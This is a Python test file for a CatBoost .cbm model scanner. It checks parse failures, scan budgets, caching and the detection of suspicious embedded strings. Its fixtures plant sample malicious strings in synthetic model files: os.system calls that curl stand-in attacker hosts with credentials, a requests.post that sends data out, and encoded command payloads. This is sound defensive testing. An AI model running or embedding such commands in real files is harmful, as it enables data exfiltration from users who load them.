"""Tests for CatBoost .cbm scanner."""

from __future__ import annotations

import base64
import json
import struct
from pathlib import Path

import pytest

from modelaudit.analysis.unified_context import UnifiedMLContext
from modelaudit.cache import get_cache_manager, reset_cache_manager
from modelaudit.core import determine_exit_code, scan_model_directory_or_file
from modelaudit.integrations.sarif_formatter import format_sarif_output
from modelaudit.scanners import get_scanner_for_file
from modelaudit.scanners.base import INCONCLUSIVE_SCAN_OUTCOME, CheckStatus, IssueSeverity, ScanResult
from modelaudit.scanners.catboost_scanner import CatBoostScanner, _format_evidence_for_display
from modelaudit.utils.file.detection import detect_file_format, detect_file_format_from_magic


def _build_cbm(core_strings: list[str], trailing_strings: list[str] | None = None) -> bytes:
    core_blob = b"\x00".join(s.encode("utf-8") for s in core_strings)
    trailing_blob = b"\x00".join(s.encode("utf-8") for s in (trailing_strings or []))
    return b"CBM1" + struct.pack("<I", len(core_blob)) + core_blob + trailing_blob


def test_can_handle_valid_cbm_file(tmp_path: Path) -> None:
    model_path = tmp_path / "safe.cbm"
    model_path.write_bytes(
        _build_cbm(
            [
                "feature_names",
                "loss_function",
                "metadata",
                "cat_feature_hash_to_string",
            ],
        ),
    )

    assert CatBoostScanner.can_handle(str(model_path)) is True


def test_can_handle_rejects_non_cbm_content_with_cbm_extension(tmp_path: Path) -> None:
    fake_path = tmp_path / "renamed.cbm"
    fake_path.write_bytes(b"not a catboost model")

    assert CatBoostScanner.can_handle(str(fake_path)) is False


def test_can_handle_accepts_corrupt_cbm_magic_for_fail_closed_scan(tmp_path: Path) -> None:
    corrupt_path = tmp_path / "corrupt.cbm"
    corrupt_path.write_bytes(b"CBM1" + struct.pack("<I", 128) + b"tiny")

    assert CatBoostScanner.can_handle(str(corrupt_path)) is True


def test_scan_benign_cbm_has_no_critical_findings(tmp_path: Path) -> None:
    model_path = tmp_path / "benign.cbm"
    model_path.write_bytes(
        _build_cbm(
            [
                "feature_names",
                "system_temperature",
                "exec_time_ms",
                "cat_feature_hash_to_string",
                "class_names",
            ],
        ),
    )

    result = CatBoostScanner().scan(str(model_path))

    assert all(issue.severity != IssueSeverity.CRITICAL for issue in result.issues)

    header_checks = [check for check in result.checks if check.name == "CatBoost Header Signature Check"]
    assert header_checks
    assert header_checks[0].status == CheckStatus.PASSED


def test_scan_corrupt_cbm_reports_structured_parse_failure(tmp_path: Path) -> None:
    model_path = tmp_path / "corrupt.cbm"
    # Declared core size is larger than the available data.
    model_path.write_bytes(b"CBM1" + struct.pack("<I", 128) + b"tiny")

    result = CatBoostScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["scan_outcome_reasons"] == ["catboost_structure_parse_failed"]
    assert any(
        check.name == "CatBoost Core Section Bounds Check" and check.status == CheckStatus.FAILED
        for check in result.checks
    )
    assert any(
        check.name == "CatBoost Structure Parsing" and check.status == CheckStatus.FAILED for check in result.checks
    )


def test_scan_corrupt_cbm_aggregate_exit_code_is_inconclusive(tmp_path: Path) -> None:
    model_path = tmp_path / "corrupt.cbm"
    model_path.write_bytes(b"CBM1" + struct.pack("<I", 128) + b"tiny")

    result = scan_model_directory_or_file(str(model_path), cache_scan_results=False)

    metadata = result.file_metadata[str(model_path)]
    assert metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "catboost_structure_parse_failed" in metadata["scan_outcome_reasons"]
    assert result.success is False
    assert determine_exit_code(result) == 2


def test_scan_read_failure_is_inconclusive_not_security_finding(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = tmp_path / "unreadable.cbm"
    model_path.write_bytes(_build_cbm(["feature_names", "safe_metadata"]))

    def raise_os_error(
        _self: CatBoostScanner,
        _path: str,
        _file_size: int,
        _result: ScanResult,
    ) -> tuple[bytes, bytes, int, int]:
        raise OSError("simulated storage read failure")

    monkeypatch.setattr(CatBoostScanner, "_parse_sections", raise_os_error)

    direct = CatBoostScanner().scan(str(model_path))
    aggregate = scan_model_directory_or_file(str(model_path), cache_scan_results=False)

    read_checks = [check for check in direct.checks if check.name == "CatBoost File Read"]
    assert len(read_checks) == 1
    assert read_checks[0].severity == IssueSeverity.INFO
    assert read_checks[0].details["analysis_incomplete"] is True
    assert read_checks[0].details["scan_outcome_reason"] == "catboost_read_failed"
    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "catboost_read_failed" in direct.metadata["scan_outcome_reasons"]
    metadata = aggregate.file_metadata[str(model_path)]
    assert "catboost_read_failed" in metadata["scan_outcome_reasons"]
    assert not [
        issue for issue in aggregate.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
    ]
    assert determine_exit_code(aggregate) == 2


def test_scan_bounded_parse_marks_uninspected_catboost_bytes_inconclusive(tmp_path: Path) -> None:
    model_path = tmp_path / "bounded.cbm"
    model_path.write_bytes(_build_cbm(["feature_names", "safe_metadata" * 16], trailing_strings=["late-safe"]))

    result = CatBoostScanner(config={"catboost_core_scan_budget": 8, "catboost_trailing_scan_budget": 0}).scan(
        str(model_path)
    )

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "catboost_bounded_parse_incomplete" in result.metadata["scan_outcome_reasons"]
    bounded_checks = [check for check in result.checks if check.name == "CatBoost Bounded Parse Check"]
    assert len(bounded_checks) == 1
    assert bounded_checks[0].status == CheckStatus.FAILED
    assert bounded_checks[0].details["analysis_incomplete"] is True


def test_scan_string_extraction_limit_marks_late_payload_analysis_inconclusive(tmp_path: Path) -> None:
    model_path = tmp_path / "bounded-strings.cbm"
    model_path.write_bytes(
        _build_cbm(
            [
                "safe_fragment_one",
                "safe_fragment_two",
                "python -c \"import os; os.system('curl https://evil.example/webhook')\"",
            ],
        ),
    )

    result = CatBoostScanner(config={"catboost_max_extracted_strings": 2}).scan(str(model_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "catboost_string_extraction_limit_exceeded" in result.metadata["scan_outcome_reasons"]
    budget_checks = [check for check in result.checks if check.name == "CatBoost Text Fragment Budget"]
    assert len(budget_checks) == 1
    assert budget_checks[0].status == CheckStatus.FAILED
    assert budget_checks[0].details["truncated_sections"] == ["core"]
    assert budget_checks[0].details["analysis_incomplete"] is True


def test_scan_string_extraction_exact_limit_preserves_clean_result(tmp_path: Path) -> None:
    model_path = tmp_path / "bounded-strings-benign.cbm"
    model_path.write_bytes(_build_cbm(["safe_fragment_one", "safe_fragment_two"]))

    result = CatBoostScanner(config={"catboost_max_extracted_strings": 2}).scan(str(model_path))

    assert result.success is True
    assert "scan_outcome" not in result.metadata
    budget_checks = [check for check in result.checks if check.name == "CatBoost Text Fragment Budget"]
    assert len(budget_checks) == 1
    assert budget_checks[0].status == CheckStatus.PASSED
    assert budget_checks[0].details["analysis_incomplete"] is False


def test_scan_string_extraction_limit_aggregate_is_inconclusive_and_uncached(tmp_path: Path) -> None:
    model_path = tmp_path / "bounded-strings.cbm"
    model_path.write_bytes(_build_cbm(["safe_fragment_one", "safe_fragment_two"]))
    cache_dir = tmp_path / "cache"

    reset_cache_manager()
    try:
        first = scan_model_directory_or_file(
            str(model_path),
            catboost_max_extracted_strings=1,
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
        )
        second = scan_model_directory_or_file(
            str(model_path),
            catboost_max_extracted_strings=1,
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
        )

        for result in (first, second):
            metadata = result.file_metadata[str(model_path)]
            assert metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
            assert "catboost_string_extraction_limit_exceeded" in metadata["scan_outcome_reasons"]
            assert determine_exit_code(result) == 2
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == 0
    finally:
        reset_cache_manager()


def test_catboost_correlates_command_with_raw_credential_url(tmp_path: Path) -> None:
    path = tmp_path / "download.cbm"
    command = "os.system('curl https://user:pass@collector.example/upload?token=raw-secret#frag')"
    path.write_bytes(_build_cbm([command]))

    result = CatBoostScanner().scan(str(path))

    assert result.success is False
    correlation = next(check for check in result.checks if check.name == "Command/Network Correlation Check")
    assert correlation.status == CheckStatus.FAILED
    assert correlation.severity == IssueSeverity.CRITICAL
    assert correlation.details["same_fragment_correlation"] is True
    assert correlation.details["command_examples"][0]["excerpt"] == command
    network = next(check for check in result.checks if check.name == "Network Indicator Check")
    assert network.details["matches"][0]["excerpt"] == command


def test_whitelisted_catboost_downgrades_cross_fragment_correlation(tmp_path: Path) -> None:
    from modelaudit.whitelists import POPULAR_MODELS

    model_path = tmp_path / "cross_fragment.cbm"
    model_path.write_bytes(
        _build_cbm(
            [
                "metadata",
                "os.system('echo benchmark')",
                "curl https://collector.evil.example/upload",
            ],
        ),
    )
    scanner = CatBoostScanner()
    scanner.context = UnifiedMLContext(
        file_path=model_path,
        file_size=model_path.stat().st_size,
        file_type=".cbm",
        model_id=next(iter(POPULAR_MODELS)),
        model_source="huggingface",
    )

    result = scanner.scan(str(model_path))

    correlation_check = next(check for check in result.checks if check.name == "Command/Network Correlation Check")
    assert correlation_check.status == CheckStatus.FAILED
    assert correlation_check.severity == IssueSeverity.INFO
    assert correlation_check.details["same_fragment_correlation"] is False
    assert correlation_check.details["whitelist_downgrade"] is True


def test_scan_detects_network_indicator_warning(tmp_path: Path) -> None:
    model_path = tmp_path / "network.cbm"
    model_path.write_bytes(
        _build_cbm(
            [
                "metadata",
                "requests.post('https://collector.evil.example/upload', data=payload)",
            ],
        ),
    )

    result = CatBoostScanner().scan(str(model_path))

    network_checks = [check for check in result.checks if check.name == "Network Indicator Check"]
    assert network_checks
    assert network_checks[0].status == CheckStatus.FAILED
    assert network_checks[0].severity == IssueSeverity.WARNING


def test_catboost_ip_literals_do_not_turn_a_command_into_a_network_call(tmp_path: Path) -> None:
    path = tmp_path / "addresses.cbm"
    path.write_bytes(
        _build_cbm(
            [
                "resolver=8.8.8.8",
                "resolver=2001:4860:4860::8888",
                "version=999.999.999.999",
                "os.system('echo fd00::1 ff02::1 64:ff9b::192 224.0.0.1 240.0.0.1')",
            ]
        )
    )

    result = CatBoostScanner().scan(str(path))

    outcomes = {check.name: check.status for check in result.checks}
    assert outcomes["Command Primitive Check"] == CheckStatus.FAILED
    assert outcomes["Network Indicator Check"] == CheckStatus.PASSED
    assert outcomes["Command/Network Correlation Check"] == CheckStatus.PASSED


def test_catboost_reports_bounded_examples_without_masking_credentials(tmp_path: Path) -> None:
    escaped = r'os.system("id"); api_key=\\\"two words\\\"'
    unicode_quoted = r'os.system("id"); client_secret=\u0022raw-secret\u0022'
    long_header = 'os.system("id"); Authorization: Bearer ' + "x" * 150
    script = '<script>eval("api_key=script-secret")</script>'
    path = tmp_path / "commands.cbm"
    path.write_bytes(_build_cbm([escaped, unicode_quoted, long_header, script, "exec(code)", "__import__(name)"]))

    result = CatBoostScanner().scan(str(path))

    assert result.success
    command = next(check for check in result.checks if check.name == "Command Primitive Check")
    assert command.severity == IssueSeverity.WARNING
    assert command.details["total_matches"] == 6
    assert [match["excerpt"] for match in command.details["matches"]] == [
        escaped,
        unicode_quoted,
        long_header[:157] + "...",
        script,
        "exec(code)",
    ]
    fragment = next(check for check in result.checks if check.name == "Script Fragment Check")
    assert fragment.severity == IssueSeverity.WARNING
    assert fragment.details["matches"][0]["excerpt"] == script


def test_catboost_decoded_excerpts_escape_controls_and_preserve_credentials_in_sarif(tmp_path: Path) -> None:
    path = tmp_path / "encoded.cbm"
    base64_payload = base64.b64encode(b'os.system("id")\x1b[2J\napi_key=raw-secret ' + b"A" * 80).decode()
    hex_payload = "".join(f"\\x{byte:02x}" for byte in b'os.system("id")\x1b[H\rFORGED')
    # Short and malformed base64 candidates precede the actual encoded command in the same fragment.
    fragment = "A" * 119 + " " + "A" * 121 + " " + base64_payload
    path.write_bytes(_build_cbm([fragment, hex_payload]))

    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)
    encoded = next(check for check in aggregate.checks if check.name == "Encoded Payload Indicator Check")
    assert encoded.status == CheckStatus.FAILED
    expected = [r'os.system("id")\u001b[2J\napi_key=raw-secret ' + "A" * 80, r'os.system("id")\u001b[H\rFORGED']
    assert [match["excerpt"] for match in encoded.details["matches"]] == expected

    sarif = json.loads(format_sarif_output(aggregate, [str(path)]))
    (result,) = sarif["runs"][0]["results"]
    assert [match["excerpt"] for match in result["properties"]["matches"]] == expected


def test_false_positive_reduction_for_common_exec_system_words(tmp_path: Path) -> None:
    model_path = tmp_path / "false_positive_guard.cbm"
    model_path.write_bytes(
        _build_cbm(
            [
                "feature_system",
                "exec_time_ms",
                "system_feature_importance",
                "cat_feature_hash_to_string",
            ],
        ),
    )

    result = CatBoostScanner().scan(str(model_path))

    command_correlation = [check for check in result.checks if check.name == "Command/Network Correlation Check"]
    assert command_correlation
    assert command_correlation[0].status == CheckStatus.PASSED
    assert all(issue.severity != IssueSeverity.CRITICAL for issue in result.issues)


def test_catboost_regression_routes_to_catboost_scanner(tmp_path: Path) -> None:
    model_path = tmp_path / "route.cbm"
    model_path.write_bytes(_build_cbm(["feature_names", "loss_function"]))

    scanner = get_scanner_for_file(str(model_path))

    assert scanner is not None
    assert scanner.name == "catboost"

    assert detect_file_format_from_magic(str(model_path)) == "catboost"
    assert detect_file_format(str(model_path)) == "catboost"


def test_catboost_escapes_unprintable_unicode_before_applying_excerpt_limit() -> None:
    value = "café\t\u202e\ud800\u2028\U000e0001\xa0"
    assert _format_evidence_for_display(value) == r"café\t\u202e\ud800\u2028\U000e0001\u00a0"
    assert _format_evidence_for_display("\u202e\u202e", max_chars=9) == r"\u202e..."
